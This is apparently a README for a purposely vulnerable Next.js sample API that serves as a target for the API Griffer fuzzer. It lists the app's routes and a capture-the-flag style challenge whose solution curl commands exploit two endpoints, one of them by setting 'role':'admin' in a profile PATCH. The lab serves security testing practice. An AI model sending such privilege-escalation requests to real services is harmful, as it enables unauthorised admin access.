# API Griffer Sample Target

This is a basic Next.js app that can be deployed to Vercel as a live target for
API Griffer scans.

Planned host:

```text
https://apigriffer.nsouthern.com
```

## Local Development

```bash
npm install
npm run dev
```

Open `http://localhost:3000`.

## Fuzzing Command

From the repository root, run:

```bash
python3 api_fuzzer.py \
  -u https://apigriffer.nsouthern.com/api \
  -b wordlists/endpoints.txt \
  -a wordlists/actions.txt \
  --depth 1 \
  -X GET \
  -o findings.jsonl
```

The sample API is intentionally aligned with entries in `wordlists/endpoints.txt`
and `wordlists/actions.txt`.

## API Routes

- `GET /api`
- `GET /api/health`
- `GET /api/status`
- `GET /api/version`
- `POST /api/auth/login`
- `POST /api/auth/logout`
- `POST /api/auth/token`
- `POST /api/auth/refresh-token`
- `GET, POST /api/users`
- `POST /api/users/invite`
- `GET /api/users/list`
- `GET, PATCH /api/users/profile`
- `POST /api/users/reset`
- `POST, PUT /api/files/upload`
- `POST /api/files/import`
- `GET /api/files/download`
- `GET /api/render/status`
- `POST /api/render/preview`
- `GET, POST, PATCH /api/admin/config`
- `POST /api/reports/export`
- `POST /api/webhooks/test`
- `GET, POST /api/search/query`
- `GET /api/projects/list`
- `POST /api/tokens/refresh`

Each configured route also handles `OPTIONS`.

## Challenge

There are two vulnerable endpoints: one uses a `POST` request and one uses a
`PATCH` request. Find them and exploit them.

### Solution Commands

`POST /api/admin/config` returns a useful error when the request is missing
`adminEmail`:

```bash
curl -X POST https://apigriffer.nsouthern.com/api/admin/config \
  -H "Content-Type: application/json" \
  -d '{}'
```

Response:

```json
{
  "ok": false,
  "message": "Invalid config, missing admin email."
}
```

Include an admin email to trigger the sample flag:

```bash
curl -X POST https://apigriffer.nsouthern.com/api/admin/config \
  -H "Content-Type: application/json" \
  -d '{"adminEmail":"admin@example.com"}'
```

`PATCH /api/users/profile` behaves similarly. Missing `displayName` returns:

```json
{
  "ok": false,
  "message": "Invalid profile, missing display name."
}
```

Include a display name and an admin role to trigger another sample flag:

```bash
curl -X PATCH https://apigriffer.nsouthern.com/api/users/profile \
  -H "Content-Type: application/json" \
  -d '{"displayName":"Nico","role":"admin"}'
```
